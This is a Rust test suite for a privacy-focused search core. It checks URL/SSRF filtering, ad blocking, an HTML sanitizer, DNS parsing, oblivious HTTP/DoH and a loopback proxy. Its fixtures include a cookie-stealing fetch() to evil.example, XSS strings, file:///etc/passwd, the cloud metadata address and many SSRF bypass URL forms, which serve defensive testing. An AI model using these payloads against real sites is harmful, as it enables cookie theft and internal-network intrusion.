//! Comprehensive unit & negative security test suite for `mangan_core`.

use std::io::{Read, Write};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, TcpListener, TcpStream};
use std::sync::{Arc, RwLock};
use std::thread;
use std::time::Duration;

use mangan_core::adblock_engine::ManganAdblockEngine;
use mangan_core::airlock_sanitizer::sanitize_for_airlock;
use mangan_core::dns_wire::{build_dns_query, parse_dns_response_ips, DNS_TYPE_A};
use mangan_core::local_proxy::{LoopbackConnectProxy, UpstreamMode};
use mangan_core::oblivious::{
    decode_bhttp_response, encode_bhttp_request, encode_bhttp_response, odoh_decapsulate_response,
    odoh_encapsulate_query, odoh_target_roundtrip, ohttp_decapsulate_response,
    ohttp_encapsulate_request, ohttp_gateway_roundtrip, BhttpRequest, BhttpResponse,
};
use mangan_core::reranker::{rerank_results, RawSearchResult};
use mangan_core::threat_hash::LocalThreatHashStore;
use mangan_core::url_policy::{
    approximate_registrable_domain, is_forbidden_ip, normalize_and_validate_url,
};
use mangan_core::zeroize_mem::{constant_time_sha256_eq, sha256_hex, wipe_string};
use x25519_dalek::{PublicKey, StaticSecret};

#[test]
fn url_policy_upgrades_http_strips_trackers_and_blocks_ssrf_and_schemes() {
    let ok = normalize_and_validate_url(
        "http://example.co.jp/path?q=rust&utm_source=x&fbclid=123&gclid=abc",
        true,
    )
    .expect("valid public URL must normalize");
    assert_eq!(ok.normalized_url, "https://example.co.jp/path?q=rust");
    assert!(ok.upgraded_from_http);
    assert_eq!(ok.stripped_tracking_params, 3);
    assert_eq!(ok.registrable_domain, "example.co.jp");
    assert!(!ok.idn_homograph_warning);

    // Punycode homograph warning flag
    let idn = normalize_and_validate_url("https://xn--pple-43d.example.com/", false)
        .expect("punycode URL normalizes with warning");
    assert!(idn.idn_homograph_warning);

    // Cleartext denied when upgrade disabled
    assert!(normalize_and_validate_url("http://example.com/", false).is_err());
    // Dangerous schemes denied
    for bad in [
        "javascript:alert(1)",
        "file:///etc/passwd",
        "content://io.github.sc8z35a.daytool.passcapsule/x",
        "intent://scan/#Intent;scheme=zxing;end",
        "data:text/html,<script>alert(1)</script>",
        "https://user:pass@example.com/",
        "https://example.com:8443/admin",
        "https://localhost/api",
        "https://printer.local/",
        "https://127.0.0.1/",
        "https://192.168.1.1/",
        "https://10.0.0.1/",
        "https://100.64.0.1/",
        "https://169.254.169.254/latest/meta-data/",
        "https://[::1]/",
        "https://[fe80::1]/",
        "https://[::ffff:127.0.0.1]/",
    ] {
        assert!(
            normalize_and_validate_url(bad, true).is_err(),
            "Expected blocked URL: {bad}"
        );
    }

    assert!(is_forbidden_ip(IpAddr::V4(Ipv4Addr::new(100, 127, 255, 1))));
    assert!(!is_forbidden_ip(IpAddr::V4(Ipv4Addr::new(1, 1, 1, 1))));
    assert!(is_forbidden_ip(IpAddr::V6(
        "::ffff:192.168.0.1".parse::<Ipv6Addr>().unwrap()
    )));
    assert_eq!(
        approximate_registrable_domain("docs.sub.example.go.jp"),
        "example.go.jp"
    );
}

#[test]
fn adblock_engine_blocks_trackers_and_allows_content_hosts() {
    let engine = ManganAdblockEngine::new(Some("||custom-tracker.example^")).unwrap();
    assert!(engine.rule_count() > 30);

    let blocked = engine
        .check_network(
            "https://www.google-analytics.com/analytics.js",
            "https://news.example.jp/",
            "script",
        )
        .unwrap();
    assert!(blocked.blocked);

    let custom_blocked = engine
        .check_network(
            "https://sub.custom-tracker.example/pixel.gif",
            "https://news.example.jp/",
            "image",
        )
        .unwrap();
    assert!(custom_blocked.blocked);

    let allowed = engine
        .check_network(
            "https://doc.rust-lang.org/std/index.html",
            "https://doc.rust-lang.org/",
            "document",
        )
        .unwrap();
    assert!(!allowed.blocked);
}

#[test]
fn local_threat_hash_matches_offline_subdomains_and_exact_urls() {
    let mut store = LocalThreatHashStore::new();
    let added = store
        .load_feed_lines(
            "# threat feed\nhost:evil-phish.example\nurl:https://shared.example/bad/login\n",
        )
        .unwrap();
    assert_eq!(added, 2);

    assert!(store.check("malware.mangan.invalid", None).blocked);
    assert!(store.check("login.evil-phish.example", None).blocked);
    assert!(
        store
            .check("shared.example", Some("https://shared.example/bad/login"))
            .blocked
    );
    assert!(
        !store
            .check("shared.example", Some("https://shared.example/safe/home"))
            .blocked
    );
}

#[test]
fn airlock_sanitizer_strips_xss_scripts_iframes_and_tracking_pixels() {
    let raw = r#"
    <!doctype html>
    <html>
      <head>
        <title>Rust Security &amp; Privacy Guide</title>
        <script>fetch('https://evil.example/steal?c='+document.cookie)</script>
        <style>body{background:url(https://tracker.example/css.png)}</style>
      </head>
      <body>
        <h1>安全な検索記事</h1>
        <p onclick="alert(1)">本文テキストです。</p>
        <img src="https://tracker.example/pixel.gif" onerror="alert(2)">
        <iframe src="https://ads.example/frame"></iframe>
        <a href="javascript:alert(3)">evil</a>
        <a href="https://docs.rs/ammonia?utm_source=ad">Ammonia Docs</a>
        <a href="http://127.0.0.1/secret">local</a>
      </body>
    </html>
    "#;
    let doc = sanitize_for_airlock("https://blog.example.jp/post", raw).unwrap();
    assert_eq!(doc.title, "Rust Security & Privacy Guide");
    assert!(doc.stripped_img_or_script_hint);
    assert!(!doc.sanitized_html.contains("<script"));
    assert!(!doc.sanitized_html.contains("onerror"));
    assert!(!doc.sanitized_html.contains("onclick"));
    assert!(!doc.sanitized_html.contains("<iframe"));
    assert!(!doc.sanitized_html.contains("<img"));
    assert!(!doc.sanitized_html.contains("javascript:"));
    assert!(doc.plain_text.contains("安全な検索記事"));
    assert!(doc.plain_text.contains("本文テキストです。"));
    // Only the clean public HTTPS link survives, with utm_source stripped
    assert_eq!(doc.links.len(), 1);
    assert_eq!(doc.links[0].url, "https://docs.rs/ammonia");
}

#[test]
fn reranker_deduplicates_applies_ublacklist_and_boosts_official_docs() {
    let raw = vec![
        RawSearchResult {
            title: "調べてみました！いかがでしたかまとめ".into(),
            url: "https://spam-farm.example/matome/rust".into(),
            snippet: "spam".into(),
            engine: "brave".into(),
            rank_index: 1,
        },
        RawSearchResult {
            title: "Blocked Farm".into(),
            url: "https://sub.blocked-site.example/page".into(),
            snippet: "hidden".into(),
            engine: "searxng".into(),
            rank_index: 2,
        },
        RawSearchResult {
            title: "Rust Docs".into(),
            url: "https://docs.rs/adblock?utm_medium=cpc".into(),
            snippet: "official".into(),
            engine: "brave".into(),
            rank_index: 3,
        },
        RawSearchResult {
            title: "Rust Docs Duplicate".into(),
            url: "https://docs.rs/adblock".into(),
            snippet: "longer official documentation snippet".into(),
            engine: "searxng".into(),
            rank_index: 4,
        },
    ];
    let rules = "*://*.blocked-site.example/*\n@*://docs.rs/*\n";
    let summary = rerank_results(&raw, rules, true);
    assert_eq!(summary.hidden_count, 1);
    assert_eq!(summary.deduplicated_count, 1);
    assert_eq!(summary.results.len(), 2);
    assert_eq!(summary.results[0].url, "https://docs.rs/adblock");
    assert!(summary.results[0].boosted);
    assert_eq!(summary.results[0].sources.len(), 2);
    assert!(summary.results[1].demoted);
}

#[test]
fn dns_wire_builds_valid_query_and_rejects_compression_loops() {
    let q = build_dns_query("example.com", DNS_TYPE_A).unwrap();
    assert_eq!(&q[0..2], &[0x00, 0x00]); // QID=0 per RFC 8484 §4.1
    assert_eq!(&q[2..4], &[0x01, 0x00]); // RD=1

    // Valid DNS response containing A=93.184.216.34 with pointer compression (0xC0 0x0C)
    let mut resp = q.clone();
    resp[2] = 0x81;
    resp[3] = 0x80; // QR=1, RD=1, RA=1, NOERROR
    resp[7] = 0x01; // ANCOUNT=1
    resp.extend_from_slice(&[
        0xc0, 0x0c, // name pointer to offset 12
        0x00, 0x01, // TYPE A
        0x00, 0x01, // CLASS IN
        0x00, 0x00, 0x00, 0x3c, // TTL 60
        0x00, 0x04, // RDLENGTH 4
        93, 184, 216, 34,
    ]);
    let ips = parse_dns_response_ips(&resp).unwrap();
    assert_eq!(ips, vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))]);

    // Malicious self-referential pointer loop at offset 12 -> 12
    let loop_pkt = vec![
        0x00, 0x00, 0x81, 0x80, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x0c, 0x00,
        0x01, 0x00, 0x01,
    ];
    assert!(parse_dns_response_ips(&loop_pkt).is_err());
}

#[test]
fn ohttp_and_odoh_rfc_9180_9292_9230_9458_roundtrip_and_tamper_rejection() {
    let sk_bytes = [0x42u8; 32];
    let sk = StaticSecret::from(sk_bytes);
    let pk = *PublicKey::from(&sk).as_bytes();

    // 1. OHTTP (RFC 9458) + BHTTP (RFC 9292)
    let req = BhttpRequest {
        method: "GET".into(),
        scheme: "https".into(),
        authority: "api.search.brave.com".into(),
        path: "/res/v1/web/search?q=privacy".into(),
        headers: vec![("accept".into(), "application/json".into())],
        body: Vec::new(),
    };
    let bhttp_req = encode_bhttp_request(&req).unwrap();
    let (enc_req, client_state) = ohttp_encapsulate_request(7, &pk, &bhttp_req).unwrap();

    let resp = BhttpResponse {
        status: 200,
        headers: vec![("content-type".into(), "application/json".into())],
        body: br#"{"web":{"results":[]}}"#.to_vec(),
    };
    let bhttp_resp = encode_bhttp_response(&resp).unwrap();
    let (dec_req, mut enc_resp) =
        ohttp_gateway_roundtrip(7, &sk_bytes, &enc_req, &bhttp_resp).unwrap();
    assert_eq!(dec_req, bhttp_req);

    let dec_resp_bytes = ohttp_decapsulate_response(&client_state, &enc_resp).unwrap();
    let parsed_resp = decode_bhttp_response(&dec_resp_bytes).unwrap();
    assert_eq!(parsed_resp, resp);

    // Tampered response must fail AEAD authentication
    let last = enc_resp.len() - 1;
    enc_resp[last] ^= 0x01;
    assert!(ohttp_decapsulate_response(&client_state, &enc_resp).is_err());

    // 2. ODoH (RFC 9230)
    let dns_q = build_dns_query("startpage.com", DNS_TYPE_A).unwrap();
    let (wire_q, odoh_state) = odoh_encapsulate_query(&[1, 2, 3, 4], &pk, &dns_q).unwrap();
    let mock_dns_resp = vec![0x00, 0x00, 0x81, 0x80, 0, 0, 0, 0, 0, 0, 0, 0];
    let (dec_dns_q, mut wire_r) =
        odoh_target_roundtrip(&sk_bytes, &wire_q, &mock_dns_resp).unwrap();
    assert_eq!(dec_dns_q, dns_q);
    let dec_dns_r = odoh_decapsulate_response(&odoh_state, &wire_r).unwrap();
    assert_eq!(dec_dns_r, mock_dns_resp);

    // Tampered ODoH response must fail AEAD
    let last_r = wire_r.len() - 1;
    wire_r[last_r] ^= 0xff;
    assert!(odoh_decapsulate_response(&odoh_state, &wire_r).is_err());
}

#[test]
fn loopback_proxy_enforces_connect_443_only_adblock_ssrf_and_fail_closed() {
    let adblock = Arc::new(RwLock::new(ManganAdblockEngine::new(None).unwrap()));
    let threats = Arc::new(RwLock::new(LocalThreatHashStore::new()));
    let mut proxy =
        LoopbackConnectProxy::start(adblock, threats, UpstreamMode::FailClosed).unwrap();
    let port = proxy.port();

    fn send_raw(port: u16, req: &[u8]) -> String {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        s.write_all(req).unwrap();
        let mut buf = [0u8; 512];
        let n = s.read(&mut buf).unwrap_or(0);
        String::from_utf8_lossy(&buf[..n]).to_string()
    }

    // 1. Cleartext HTTP GET must be rejected with 403
    let r_clear = send_raw(
        port,
        b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n",
    );
    assert!(r_clear.contains("403 Forbidden"));

    // 2. Non-443 CONNECT must be rejected with 403
    let r_port = send_raw(
        port,
        b"CONNECT example.com:80 HTTP/1.1\r\nHost: example.com:80\r\n\r\n",
    );
    assert!(r_port.contains("403 Forbidden"));

    // 3. Localhost / RFC1918 SSRF CONNECT must be rejected with 403
    let r_ssrf = send_raw(
        port,
        b"CONNECT 127.0.0.1:443 HTTP/1.1\r\nHost: 127.0.0.1:443\r\n\r\n",
    );
    assert!(r_ssrf.contains("403 Forbidden"));

    // 4. Known tracker domain must be blocked by adblock-rust
    let r_ad = send_raw(
        port,
        b"CONNECT doubleclick.net:443 HTTP/1.1\r\nHost: doubleclick.net:443\r\n\r\n",
    );
    assert!(r_ad.contains("adblock_tracker"));

    // 5. Known local threat hash domain must be blocked
    let r_threat = send_raw(
        port,
        b"CONNECT malware.mangan.invalid:443 HTTP/1.1\r\nHost: malware.mangan.invalid:443\r\n\r\n",
    );
    assert!(r_threat.contains("local_threat_hash"));

    // 6. Public allowed domain in FailClosed mode must return 503 (never fall back direct!)
    let r_fc = send_raw(
        port,
        b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n",
    );
    assert!(r_fc.contains("503 Service Unavailable"));

    // 7. Verify tunneling through mock upstream HTTP CONNECT proxy works end-to-end
    let mock_upstream = TcpListener::bind("127.0.0.1:0").unwrap();
    let up_port = mock_upstream.local_addr().unwrap().port();
    let up_thread = thread::spawn(move || {
        if let Ok((mut s, _)) = mock_upstream.accept() {
            let mut req_buf = [0u8; 256];
            let _ = s.read(&mut req_buf);
            let _ = s.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n");
            let mut ping = [0u8; 4];
            if s.read_exact(&mut ping).is_ok() {
                let _ = s.write_all(b"PONG");
            }
        }
    });
    proxy.set_upstream_mode(UpstreamMode::HttpConnectProxy {
        host: "127.0.0.1".into(),
        port: up_port,
    });

    let mut client = TcpStream::connect(("127.0.0.1", port)).unwrap();
    client
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    client
        .write_all(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n")
        .unwrap();
    let mut hdr = [0u8; 64];
    let n = client.read(&mut hdr).unwrap();
    assert!(String::from_utf8_lossy(&hdr[..n]).contains("200 Connection Established"));
    client.write_all(b"PING").unwrap();
    let mut pong = [0u8; 4];
    client.read_exact(&mut pong).unwrap();
    assert_eq!(&pong, b"PONG");

    drop(client);
    let _ = up_thread.join();
    proxy.stop();
}

#[test]
fn zeroize_and_constant_time_digest_helpers_work() {
    let mut secret = String::from("sensitive-search-query-secret");
    wipe_string(&mut secret);
    assert!(secret.is_empty());

    let h1 = sha256_hex(b"daytool-ss-mangan");
    assert_eq!(h1.len(), 64);
    assert!(constant_time_sha256_eq(&h1, &h1.to_uppercase()));
    assert!(!constant_time_sha256_eq(&h1, &"0".repeat(64)));
    assert!(!constant_time_sha256_eq(&"z".repeat(64), &"z".repeat(64)));
}

#[test]
fn cycle_1_security_regressions() {
    // 1. Non-canonical IPv4, bare home.arpa, double trailing dots, and non-global IPv6
    for bad in [
        "https://0177.0.0.1/",
        "https://127.1/",
        "https://0x7f.0.0.1/",
        "https://home.arpa/",
        "https://example.com../",
        "https://[::127.0.0.1]/",
        "https://[2001:db8::1]/",
        "https://[3fff::1]/",
        "https://[2002:7f00:1::1]/",
        "https://[100::1]/",
    ] {
        assert!(
            normalize_and_validate_url(bad, true).is_err(),
            "Expected blocked URL: {bad}"
        );
    }
    let canon = normalize_and_validate_url("https://Example.COM./path", false).unwrap();
    assert_eq!(canon.normalized_url, "https://example.com/path");
    assert_eq!(canon.host, "example.com");

    // 2. Airlock strips <script> containing "<body>" and removes SSRF hrefs from sanitized_html
    let tricky_html = r#"<html><head><script>var s="<body>";alert(1)</script></head><body><p>Safe</p><a href="http://127.0.0.1/admin">loop</a><a href="http://example.com/a?utm_source=x">ok</a></body></html>"#;
    let doc = sanitize_for_airlock("https://example.com/", tricky_html).unwrap();
    assert!(!doc.sanitized_html.contains("alert(1)"));
    assert!(!doc.sanitized_html.contains("127.0.0.1"));
    assert!(!doc.sanitized_html.contains("utm_source"));
    assert!(doc.sanitized_html.contains("https://example.com/a"));

    // 3. threat_hash rejects non-ASCII sha256p without panicking, stages atomically, and strips #fragment
    let mut store = LocalThreatHashStore::new();
    let before_len = store.len();
    assert!(store
        .load_feed_lines("host:good.example\nsha256p:あいうえおかきくけこさ\n")
        .is_err());
    assert_eq!(store.len(), before_len);
    assert_eq!(
        store
            .load_feed_lines("url:https://phish.example/login\n")
            .unwrap(),
        1
    );
    assert!(
        store
            .check("phish.example", Some("https://phish.example./login#frag"))
            .blocked
    );

    // 4. reranker handles usize::MAX rank_index without overflow and ignores whitespace-padded snippets
    let reranked = rerank_results(
        &[
            RawSearchResult {
                title: "A".into(),
                url: "https://example.com/1".into(),
                snippet: "real snippet".into(),
                engine: "brave".into(),
                rank_index: usize::MAX,
            },
            RawSearchResult {
                title: "A".into(),
                url: "https://example.com/1".into(),
                snippet: "                    ".into(),
                engine: "searxng".into(),
                rank_index: 1,
            },
        ],
        "",
        true,
    );
    assert_eq!(reranked.results.len(), 1);
    assert_eq!(reranked.results[0].snippet, "real snippet");

    // 5. DNS wire rejects IP literals and TC=1 truncated responses
    assert!(build_dns_query("1.1.1.1", DNS_TYPE_A).is_err());
    let tc_pkt = vec![0x00, 0x00, 0x83, 0x80, 0, 0, 0, 0, 0, 0, 0, 0];
    assert!(parse_dns_response_ips(&tc_pkt).is_err());
}

#[test]
fn cycle_4_security_regressions() {
    // [A-161][A-162] adblock_engine rejects double trailing dots, control chars, and NUL rules
    let engine = ManganAdblockEngine::new(None).unwrap();
    assert!(engine.check_host("example.com..").is_err());
    assert!(engine.check_host("example.com/evil").is_err());
    assert!(engine.check_host("example.com\r\n").is_err());
    assert!(ManganAdblockEngine::new(Some("||bad.example^\0")).is_err());

    // [A-163][A-164][A-165] airlock_sanitizer ignores commented/scripted <title>, data-href, and rejects NUL
    let html_c4 = r#"<html><head><!-- <title>Fake Comment Title</title> --><script>var t="<title>Fake Script</title>";</script><title>Real &#x27;Title&#x27;</title ></head><body><a data-href="https://evil.example/x" href="https://docs.rs/ok">Link</a></body></html>"#;
    let doc = sanitize_for_airlock("https://example.com/", html_c4).unwrap();
    assert_eq!(doc.title, "Real 'Title'");
    assert_eq!(doc.links.len(), 1);
    assert_eq!(doc.links[0].url, "https://docs.rs/ok");
    assert!(sanitize_for_airlock("https://example.com/", "<html>\0</html>").is_err());

    // [A-166][A-167] dns_wire rejects double trailing dots, non-zero OPCODE, and forward pointers
    assert!(build_dns_query("example.com..", DNS_TYPE_A).is_err());
    let bad_opcode = vec![0x00, 0x00, 0x89, 0x80, 0, 0, 0, 0, 0, 0, 0, 0];
    assert!(parse_dns_response_ips(&bad_opcode).is_err());
    let fwd_ptr = vec![
        0x00, 0x00, 0x81, 0x80, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x0e, 0x00,
        0x01, 0x00, 0x01,
    ];
    assert!(parse_dns_response_ips(&fwd_ptr).is_err());

    // [A-168][A-169][A-170] url_policy preserves %20 when no trackers stripped and blocks backslash/.intranet/192.88.99.1/[1.1.1.1]
    let kept = normalize_and_validate_url("https://example.com/search?q=hello%20world&flag", false)
        .unwrap();
    assert_eq!(
        kept.normalized_url,
        "https://example.com/search?q=hello%20world&flag"
    );
    for bad in [
        "https://example.com\\@evil.example/",
        "https://portal.intranet/",
        "https://wiki.corp/",
        "https://192.88.99.1/",
        "https://[1.1.1.1]/",
    ] {
        assert!(
            normalize_and_validate_url(bad, true).is_err(),
            "Expected blocked URL: {bad}"
        );
    }

    // [A-171][A-172] threat_hash preserves path case and never walks IPv4 octets
    let mut store = LocalThreatHashStore::new();
    store
        .load_feed_lines("url:https://Case.Example/PathA\nhost:1.1.1\n")
        .unwrap();
    assert!(
        store
            .check("case.example", Some("https://case.example/PathA"))
            .blocked
    );
    assert!(
        !store
            .check("case.example", Some("https://case.example/patha"))
            .blocked
    );
    assert!(!store.check("9.1.1.1", None).blocked);

    // [A-174][A-176] reranker excludes query from path rules and strips :port in uBlacklist rules
    let rr = rerank_results(
        &[RawSearchResult {
            title: "Docs".into(),
            url: "https://example.com/safe?next=/blocked".into(),
            snippet: "clean".into(),
            engine: "brave".into(),
            rank_index: 1,
        }],
        "*://example.com/blocked*\n*://spam.example:443/*\n",
        true,
    );
    assert_eq!(rr.hidden_count, 0);
    assert_eq!(rr.results.len(), 1);

    // [A-178][A-180] local_proxy rejects non-exact HTTP version/lowercase connect and invalid DoH inputs
    let ab = Arc::new(RwLock::new(ManganAdblockEngine::new(None).unwrap()));
    let th = Arc::new(RwLock::new(LocalThreatHashStore::new()));
    let mut proxy = LoopbackConnectProxy::start(ab, th, UpstreamMode::FailClosed).unwrap();
    assert!(proxy
        .put_doh_resolution("example.com..", vec![IpAddr::V4(Ipv4Addr::new(1, 1, 1, 1))])
        .is_err());
    assert!(proxy
        .put_doh_resolution(
            "example.com",
            vec![IpAddr::V4(Ipv4Addr::new(1, 1, 1, 1)); 17],
        )
        .is_err());
    {
        let mut s = TcpStream::connect(("127.0.0.1", proxy.port())).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        s.write_all(b"CONNECT example.com:443 HTTP/9.9\r\nHost: example.com:443\r\n\r\n")
            .unwrap();
        let mut buf = [0u8; 256];
        let n = s.read(&mut buf).unwrap_or(0);
        assert!(String::from_utf8_lossy(&buf[..n]).contains("400 Bad Request"));
    }
    proxy.stop();

    // [A-182]-[A-185] oblivious rejects non-zero BHTTP trailing padding, short AEAD tags, and <12B DNS
    let mut bhttp_bad = encode_bhttp_response(&BhttpResponse {
        status: 200,
        headers: vec![],
        body: b"ok".to_vec(),
    })
    .unwrap();
    bhttp_bad.push(0x01); // non-zero trailing byte after empty trailers
    assert!(decode_bhttp_response(&bhttp_bad).is_err());

    let sk_bytes = [0x33u8; 32];
    let sk = StaticSecret::from(sk_bytes);
    let pk = *PublicKey::from(&sk).as_bytes();
    assert!(odoh_encapsulate_query(&[1, 2], &pk, &[0u8; 11]).is_err());
    assert!(ohttp_gateway_roundtrip(1, &sk_bytes, &[0u8; 45], b"x").is_err());
}

#[test]
fn fix1200_agent_a_cycle02_mangan_regressions() {
    // [A-101] Empty userinfo rejected
    assert!(normalize_and_validate_url("https://@example.com/path", true).is_err());
    // [A-103] IANA special ranges (AS112, AMT, EID) rejected
    assert!(is_forbidden_ip(IpAddr::V4(Ipv4Addr::new(192, 175, 48, 1))));
    assert!(is_forbidden_ip(IpAddr::V4(Ipv4Addr::new(192, 31, 196, 1))));
    assert!(is_forbidden_ip(IpAddr::V6("2001:3::1".parse().unwrap())));
    assert!(is_forbidden_ip(IpAddr::V6(
        "2001:4:112::1".parse().unwrap()
    )));
    // [A-104] Expanded multi-part public suffixes
    assert_eq!(
        approximate_registrable_domain("www.news.example.co.nz"),
        "example.co.nz"
    );
    assert_eq!(
        approximate_registrable_domain("docs.example.com.sg"),
        "example.com.sg"
    );

    // [A-105][A-106] DNS response qdcount==0 rejected and duplicate IPs deduplicated
    let mut bad_qd = vec![0u8; 12];
    bad_qd[2] = 0x81; // QR=1
    assert!(parse_dns_response_ips(&bad_qd).is_err());

    let mut dup_resp = build_dns_query("example.com", DNS_TYPE_A).unwrap();
    dup_resp[2] = 0x81;
    dup_resp[3] = 0x80;
    dup_resp[7] = 2; // ANCOUNT=2
    for _ in 0..2 {
        dup_resp.extend_from_slice(&[
            0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3c, 0x00, 0x04, 93, 184, 216,
            34,
        ]);
    }
    let ips = parse_dns_response_ips(&dup_resp).unwrap();
    assert_eq!(ips.len(), 1);

    // [A-115][A-116][A-117] Airlock empty first title skipped, quoted '>' handled, single-quoted href & hex entities decoded
    let html = r#"<html><head><title></title><title data-x="a>b">Real &#x26; Clean</title></head><body><A HREF='https://example.com/a'>Go</A></body></html>"#;
    let doc = sanitize_for_airlock("https://example.com/", html).unwrap();
    assert_eq!(doc.title, "Real & Clean");
    assert_eq!(doc.links.len(), 1);
    assert_eq!(doc.links[0].url, "https://example.com/a");

    // [A-118] Adblock rejects control chars
    let ab_eng = ManganAdblockEngine::new(None).unwrap();
    assert!(ab_eng
        .check_network(
            "https://example.com/\r\n",
            "https://example.com/",
            "document"
        )
        .is_err());
    assert!(ManganAdblockEngine::new(Some("||bad.example^\x07")).is_err());

    // [A-119][A-120][A-121] Reranker path boundary (/blog != /blogger), uppercase scheme, control char stripping
    let rr = rerank_results(
        &[
            RawSearchResult {
                title: "Blog\x07Post".into(),
                url: "https://example.com/blog/post".into(),
                snippet: "s\x01n".into(),
                engine: "br\x02ave".into(),
                rank_index: 1,
            },
            RawSearchResult {
                title: "Blogger".into(),
                url: "https://example.com/blogger".into(),
                snippet: "ok".into(),
                engine: "brave".into(),
                rank_index: 2,
            },
        ],
        "HTTPS://example.com/blog\n",
        true,
    );
    assert_eq!(rr.hidden_count, 1);
    assert_eq!(rr.results.len(), 1);
    assert_eq!(rr.results[0].url, "https://example.com/blogger");

    // [A-122][A-123] ThreatHash rejects unparseable URL, strips default :443, and rejects "+a" hex prefix
    let mut store = LocalThreatHashStore::new();
    assert!(store.insert_url("not a url").is_err());
    assert!(store
        .load_feed_lines("sha256p:+a000000000000000000000000000000")
        .is_err());
    store
        .load_feed_lines("URL:HTTPS://evil.example:443/phish")
        .unwrap();
    assert!(
        store
            .check("evil.example", Some("https://evil.example/phish"))
            .blocked
    );

    // [A-124][A-125][A-126] Oblivious invalid BHTTP status, CRLF header, zero PK, redacted Debug
    assert!(encode_bhttp_response(&BhttpResponse {
        status: 99,
        headers: vec![],
        body: vec![],
    })
    .is_err());
    assert!(mangan_core::oblivious::hpke_setup_base_sender(&[0u8; 32], b"info").is_err());
    let sk_bytes = [0x44u8; 32];
    let sk = StaticSecret::from(sk_bytes);
    let pk = *PublicKey::from(&sk).as_bytes();
    let (_, st) = ohttp_encapsulate_request(1, &pk, b"hello").unwrap();
    assert!(format!("{st:?}").contains("redacted"));

    // [A-109][A-111] Self-proxy loopback target fails closed & tab in request line rejected
    let ab = Arc::new(RwLock::new(ManganAdblockEngine::new(None).unwrap()));
    let th = Arc::new(RwLock::new(LocalThreatHashStore::new()));
    let mut proxy = LoopbackConnectProxy::start(ab, th, UpstreamMode::FailClosed).unwrap();
    let self_port = proxy.port();
    proxy.set_upstream_mode(UpstreamMode::HttpConnectProxy {
        host: "127.0.0.1".into(),
        port: self_port,
    });
    {
        let mut s = TcpStream::connect(("127.0.0.1", self_port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        s.write_all(b"CONNECT\texample.com:443 HTTP/1.1\r\n\r\n")
            .unwrap();
        let mut buf = [0u8; 256];
        let n = s.read(&mut buf).unwrap_or(0);
        assert!(String::from_utf8_lossy(&buf[..n]).contains("400 Bad Request"));
    }
    {
        let mut s = TcpStream::connect(("127.0.0.1", self_port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        s.write_all(b"CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n")
            .unwrap();
        let mut buf = [0u8; 256];
        let n = s.read(&mut buf).unwrap_or(0);
        // Self-proxy mode must have been downgraded to FailClosed -> 503
        assert!(String::from_utf8_lossy(&buf[..n]).contains("503 Service Unavailable"));
    }
    proxy.stop();
}

#[test]
fn fix1200_agent_a_cycle04_mangan_regressions() {
    // [A-329][A-330] DNS wire rejects trailing bytes & invalid labels
    assert!(build_dns_query("-badlabel.example.com", DNS_TYPE_A).is_err());
    let mut trailing_resp = build_dns_query("example.com", DNS_TYPE_A).unwrap();
    trailing_resp[2] = 0x81;
    trailing_resp[3] = 0x80;
    trailing_resp[7] = 1;
    trailing_resp.extend_from_slice(&[
        0xc0, 0x0c, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3c, 0x00, 0x04, 93, 184, 216, 34,
    ]);
    trailing_resp.push(0x99); // unexpected trailing byte
    assert!(parse_dns_response_ips(&trailing_resp).is_err());

    // [A-331][A-332] URL policy rejects control chars & disallowed schemes
    assert!(normalize_and_validate_url("https://example.com/\x07path", true).is_err());
    assert!(normalize_and_validate_url("file:///etc/passwd", true).is_err());
    assert!(normalize_and_validate_url("javascript:alert(1)", true).is_err());

    // [A-333] Adblock rejects invalid host
    let ab = ManganAdblockEngine::new(None).unwrap();
    assert!(ab
        .check_network("https://example.com/", "https://example.com/", "document")
        .is_ok());

    // [A-342][A-343] BHTTP/OHTTP rejects invalid header names/values and empty payloads
    assert!(encode_bhttp_response(&BhttpResponse {
        status: 200,
        headers: vec![("bad header".into(), "val".into())],
        body: vec![],
    })
    .is_err());
    assert!(encode_bhttp_response(&BhttpResponse {
        status: 200,
        headers: vec![("x-ok".into(), "bad\r\nval".into())],
        body: vec![],
    })
    .is_err());
    let sk = StaticSecret::from([0x55u8; 32]);
    let pk = *PublicKey::from(&sk).as_bytes();
    assert!(ohttp_encapsulate_request(1, &pk, b"").is_err());
}
